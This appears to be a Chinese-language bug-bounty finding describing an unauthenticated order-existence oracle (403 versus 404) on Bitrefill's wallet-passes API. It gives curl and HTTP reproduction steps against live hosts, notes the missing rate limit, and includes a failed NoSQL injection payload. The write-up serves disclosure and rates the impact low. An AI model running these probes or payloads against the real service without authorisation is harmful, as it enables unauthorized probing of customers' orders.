# Bitrefill wallet-passes 未鉴权订单存在性 oracle（403 / 404 二分）

## 一句话
两个入口在**完全无 Cookie / Authorization** 下对同一 `order_id` 给出稳定二分支：

| 条件 | 响应 |
|---|---|
| 订单不存在（24hex 结构合法） | `404` `{"error":"missing_param","message":"Order not found"}`（LEN=53） |
| 订单存在、`access_token` 错 | `403` `{"error":"missing_param","message":"Wrong \`access_token\` for order"}`（LEN=68） |

同端点、同 token、仅 `order_id` 真假变化 → 构成未鉴权的订单存在性判定通道。
**注意：拿不到 PKPass / 兑换码**，凭证旁路不成立（见「已证否」）。

## 前置条件
- 无需账号、Cookie、Authorization
- 一个 24 位 hex 的订单 ObjectId（可来自订单链接 `/order/{id}/{token}`、Referer、客服截图、日志）
- 建议美国出口：非 US 出口部分路径会撞 `country_block`
  ```bash
  curl -sS --noproxy '*' https://www.bitrefill.com/cdn-cgi/trace | grep -E '^(ip|loc)='
  # 期望 loc=US
  ```

## 复现步骤（三发判定 + 一发正控）

### 1) 分支 B（不存在）基线
```bash
curl -sS --noproxy '*' -w '\n[%{http_code} LEN=%{size_download}]\n' \
  'https://api.bitrefill.com/v1/rebeca/wallet-passes?order_id=0123456789abcdef01234567&access_token=AAAAAAAAAAAAAAAAAAAA'
# HTTP/2 404  LEN=53
# {"error":"missing_param","message":"Order not found"}
```

### 2) 分支 A（存在、token 错）—— 判据核心
```bash
curl -sS --noproxy '*' -w '\n[%{http_code} LEN=%{size_download}]\n' \
  'https://api.bitrefill.com/v1/rebeca/wallet-passes?order_id=<EXISTING_ID>&access_token=AAAAAAAAAAAAAAAAAAAA'
# HTTP/2 403  LEN=68
# {"error":"missing_param","message":"Wrong `access_token` for order"}
```
与步骤 1 相比：**端点相同、token 相同、出口相同，唯一变量是 order_id 真假** → 403/404 分叉即 oracle。

### 3) www 域同款（POST JSON）
```http
POST https://www.bitrefill.com/api/accounts/wallet-passes HTTP/1.1
Content-Type: application/json

{"order_id":"<EXISTING_ID>","access_token":"ZZZZZZZZZZZZZZZZZZZZ"}
```
`403 LEN=68`，与 api 域逐字同构（两域共享同一业务实现）。

### 4) 正控：证明是真实业务处理器，不是 WAF / 拦截层
用自有订单的正确双要素（`access_token` 就是订单链接里的 24 位随机串）：
```http
POST https://www.bitrefill.com/api/accounts/wallet-passes HTTP/1.1
Content-Type: application/json

{"order_id":"<OWN_ORDER_ID>","access_token":"<REDACTED>"}
```
```
HTTP/2 200
Content-Type: application/vnd.apple.pkpass
Content-Disposition: attachment; filename=card.pkpass
LEN ≈ 43813
```
`pass.json` 内含 `card-code` / `barcodes[0].message`（兑换码）与 `serialNumber`（=order_id）。
→ 200 出 pkpass，前面的 403/404 才可判定为业务代码内部两条真实分支。

## 判据
- 仅 `order_id` 真假变化 → 状态码 404 vs 403 二分、LEN 53 vs 68 → oracle 成立
- 全程无 Cookie / Authorization → 未鉴权
- 步骤 4 正控 200 + pkpass → 排除拦截层伪造
- 两域（www 与 api）同时复现 → 非单点配置失误

## 已证否（同端点，别重复试）
- **凭证旁路不成立**：真实 `order_id` + 自造 token，在 www 与 api 两域稳定 403、无任何 pass 结构；
  对「已发货、确实有兑换码」的订单同样 403。想靠 oracle 拿码是死路。
- **NoSQL 注入不成立**：`{"order_id":"<real>","access_token":{"$ne":null}}` → 403 LEN=68，
  对象型 token 未被当作查询表达式求值。
- **非 24hex 的 order_id** → 500 unhandled（ObjectId cast 未捕获），是解析缺陷不是新的信息面。

## 常见失败原因
1. **拿到 404 就以为"端点不存在"** —— 先确认 order_id 是 24 位 hex；格式不对会 500，不是 404。
2. **403 就当成"被拦了"** —— 必须做步骤 4 的正控；不能 200 出 pkpass 就不能断言 403 是业务分支。
3. **非美出口** → `country_block` 或其它 4xx，会污染二分判据（假阳性/假阴性都会出现）。
4. **两个域的方法搞混** —— www 域该功能是 `POST` + JSON body；api 域是 `GET` + query string。
5. **误把「有 order_id 就能判断存在」当高危** —— 见下面边界，必须如实降级。

## 影响与边界（诚实标注）
- 只泄漏「该 ObjectId 对应订单是否存在」，**不泄漏金额、商品、邮箱、兑换码**。
- ObjectId = 4B 时间戳 + 5B 随机 + 3B 计数，随机段逐单不同 → **无法顺序枚举**，
  只能对已经获得的 id 做存在性确认。
- api 域该路由**无速率限制**（实测 76 连发零 429）→ 可无限次判定。
- 实际风险：把「可能要盲试 access_token」的场景降级为「先确认 id 有效，再集中尝试」。
  但 access_token 同为 24 位随机串，故仍不构成接管的现实路径，定级 low。
- 与 kb#656（Bitrefill **cart** IDOR，cart_id 即凭据）不是同一问题：那条能直接读/改别人的购物车，
  本条只泄露订单存在性，不可混用结论。